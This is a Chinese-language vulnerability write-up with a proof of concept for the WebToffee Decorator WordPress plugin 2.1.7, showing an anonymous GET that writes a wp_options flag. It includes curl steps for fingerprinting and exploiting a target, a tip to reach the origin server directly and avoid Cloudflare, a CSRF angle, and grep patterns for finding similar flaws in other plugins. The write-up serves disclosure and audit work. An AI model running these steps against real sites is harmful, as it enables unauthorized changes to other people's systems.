# WebToffee Decorator 2.1.7 — after_auth_redirect 缺 nonce+capability → 匿名 GET 未授权写 wp_options

## 一、适用面与前置

- WordPress + WooCommerce 站点，启用 **WebToffee Decorator** 插件，slug = `decorator-woocommerce-email-customizer`，版本 ≤ 2.1.7（实测 2.1.7）
- 无需任何账号 / Cookie / Authorization / X-WP-Nonce
- **必须直连源站**：`curl --noproxy '*'`。经 HTTP 代理会被前置 Cloudflare 拦成 `Just a moment...` 挑战页，会把负样本污染成假阴性
- UA 用浏览器串（Chrome/130 一类）

## 二、定版（只用公开资产，不碰后台）

插件目录可直读时，逐个探 slug × 大小写 readme（**只探小写 `readme.txt` 会假阴性，两种大小写都要试，同时探目录本身**）：

```bash
T=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

for s in decorator-woocommerce-email-customizer decorator email-customizer-for-woocommerce wc-decorator decorator-email-customizer; do
  for f in readme.txt README.txt; do
    printf '%-55s %-12s ' "$s" "$f"
    curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' -A "$UA" "$T/wp-content/plugins/$s/$f"
  done
done
```

命中形如：`decorator-woocommerce-email-customizer/readme.txt → 200, 30,002B`，其中 `Stable tag: 2.1.7`。
再取官方包对照源码（下载后确认主文件头部 `* Version: 2.1.7`，并与线上 readme.txt 逐字节比对，避免同名不同版）：

```
https://downloads.wordpress.org/plugin/decorator-woocommerce-email-customizer.2.1.7.zip
```

## 三、源码根因

`includes/storefrog/class-storefrog-connector.php`（约 916-938 行），注册在 `add_action('init', [$this,'after_auth_redirect'], 11)`：

```php
public function after_auth_redirect(){
    if ( ! is_admin() ) { return; }                       // ← 唯一的"门槛"，与登录态无关
    if( isset($_GET['page'],$_GET['tab'],$_GET['success'])
        && 'wbte-decorator-connector' === $_GET['page']
        && 'tab2' === $_GET['tab'] ){
        if( sanitize_text_field(wp_unslash($_GET['success'])) ){
            update_option($this->show_warning_option, false);
        } else {
            $this->show_warning = true;
            update_option( $this->show_warning_option, true );   // ← 写入 true
        }
        wp_redirect('https://marketing.webtoffee.com/dashboard/'); exit;
    }
}
```

**没有 nonce、没有 current_user_can、没有 is_user_logged_in** —— 条件全部由 `$_GET` 满足。
`is_admin()` 只判定"本次请求是否落在 /wp-admin/ 下"，不判定是否已登录，因此匿名请求可直接进入函数体。

参数语义（易错点）：
- `success=0` → `sanitize_text_field("0")` 为 falsy → 走 else，**写 true**
- `success=`（空串）同样走 else，写 true
- `success=1` → 走 if，把 option 写回 **false**（这也让该写入可逆、可反复触发）

同文件里同命名空间还有 3 条 REST 路由（其中 2 条 `permission_callback => '__return_true'`），`warning-status` 正好提供天然的读回通道：

```php
register_rest_route('wc/v3','/decorator/warning-status', [ 'methods'=>'GET',  'callback'=>'get_warning_status_rest', 'permission_callback'=>'__return_true' ]);   // 读 option
register_rest_route('wc/v3','/decorator/clear-warning',  [ 'methods'=>'POST', 'callback'=>'clear_warning_rest',     'permission_callback'=>'__return_true' ]);   // 写 false
register_rest_route('wc/v3','/decorator/disconnect',     [ 'methods'=>'POST', 'callback'=>'disconnect_storefrog_rest','permission_callback'=>[$this,'check_disconnect_permission'] ]); // 走 wc_rest_check_manager_permissions('settings','edit')
```

## 四、三步复现（判据是落库，不是状态码）

```bash
T=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 0) 基线：读回当前 option
curl -sk -m 20 --noproxy '*' -A "$UA" "$T/wp-json/wc/v3/decorator/warning-status"
# → 200 / 32B  {"success":true,"warning":false}

# 1) 匿名触发（零 Cookie、零 Authorization、零 nonce）
curl -sk -i -m 20 --noproxy '*' -A "$UA" \
  "$T/wp-admin/?page=wbte-decorator-connector&tab=tab2&success=0"
# → HTTP/2 302
#   location: https://marketing.webtoffee.com/dashboard/
#   (无 Set-Cookie)

# 2) 立刻回读同一 option
curl -sk -m 20 --noproxy '*' -A "$UA" "$T/wp-json/wc/v3/decorator/warning-status"
# → 200 / 31B  {"success":true,"warning":true}
```

**false → true 的持久化翻转** 才是成立判据；302 本身只证明"进了分支并执行到 wp_redirect"，单看 302 会把假阳性算成成功。

可复现性补充：再打 `...&tab=tab2&success=1` → option 回 false；随后再打 `success=0` → 又变 true。可反复、可逆、无凭据。

## 五、为什么是"未授权"而不是"功能正常"——三条辅助判据

1. **没被登录墙拦**：正常未登录访问 `/wp-admin/` 应 302 到 `/wp-login.php?redirect_to=...&reauth=1`。此处 302 到营销后台，说明写入发生在 WordPress `auth_redirect()` **之前**（`init` 优先级 11，早于 `admin_init`）。
2. **同插件同命名空间有反例**（阴性对照，必做）：

```bash
curl -sk -m 20 --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{}' \
  "$T/wp-json/wc/v3/decorator/disconnect"
# → HTTP 401 / 98B
#   {"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":401}}
#   带低权应用口令 Basic 时为 403 同 code
```

   `disconnect` 有 `wc_rest_check_manager_permissions('settings','edit')` 保护并正常工作 ⇒ 排除"整站任何请求都放行 / WAF 兜底 302"的假阳性。
3. **缺失的是标准 WordPress 双重校验**（nonce + capability），不是业务设计如此。这同时意味着可 CSRF 式利用：诱导已登录管理员访问该 URL 即可在管理员会话下改后台状态。

## 六、影响与定级边界（medium，不夸大）

可直接达成：
- 零凭据、可重复、可逆地改写 `wp_options` 中的 `wbte_decorator_show_warning`
- 该 option 被后台 Connector 页读取（源码同函数内 `$this->show_warning = true` 赋值、页面读该 option 决定告警渲染），即控制管理后台是否展示告警分支
- 把同插件"`clear-warning` 匿名可写但观察不到差异"的疑点，补成了"同插件存在可观测落库的匿名写"

不能直接达成：
- 该 option 是布尔状态位，不含凭据
- 不能借此读/写订单、支付网关配置或 `wp_options` 其它键
- 不能直接推进到支付密钥 / 订单状态篡改

## 七、失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 响应是 `<title>Just a moment...</title>` 挑战页 | 走了代理或非直连 → 加 `--noproxy '*'`、换浏览器 UA 重测 |
| 302 到 `/wp-login.php?redirect_to=...` | 目标站点/版本不含该钩子，或插件未启用；先按第二节确认插件目录与 readme |
| 302 到营销后台但回读仍为 false | `warning-status` 被其它插件/缓存覆盖，或回读到的是对象缓存旧值；等 1-2 秒重读、或用带 `?nocache=` 变体；也可能 `success` 传成了真值（1）故写的是 false |
| `warning-status` 返回 404 rest_no_route | 插件版本不同（该端点 2.1.x 才有）或 REST 被整体禁用；改用其它读回手段（对比后台页面 HTML） |
| `/wp-admin/?page=...` 直接 200 出登录页 HTML | `is_admin()` 为真但页面被 auth_redirect 拦截前已输出 → 抓包确认有没有 `location:` 头 |

## 八、同类推广

这是「**钩子里的状态写入缺少 nonce + capability，只靠 `is_admin()` 当门禁**」的一类模式，不限本插件：审计其它 WooCommerce 插件时，优先 grep

```
add_action('init'
add_action('admin_init'
update_option( $_
$_GET['page']
```

看到 `update_option` 前后没有 `check_admin_referer` / `wp_verify_nonce` / `current_user_can` 的，直接按本流程验证：挑一个有**读回通道**（REST 或前台可见状态位）的 option，做 false→true 翻转对比，就能把"疑似"变成"可复现"。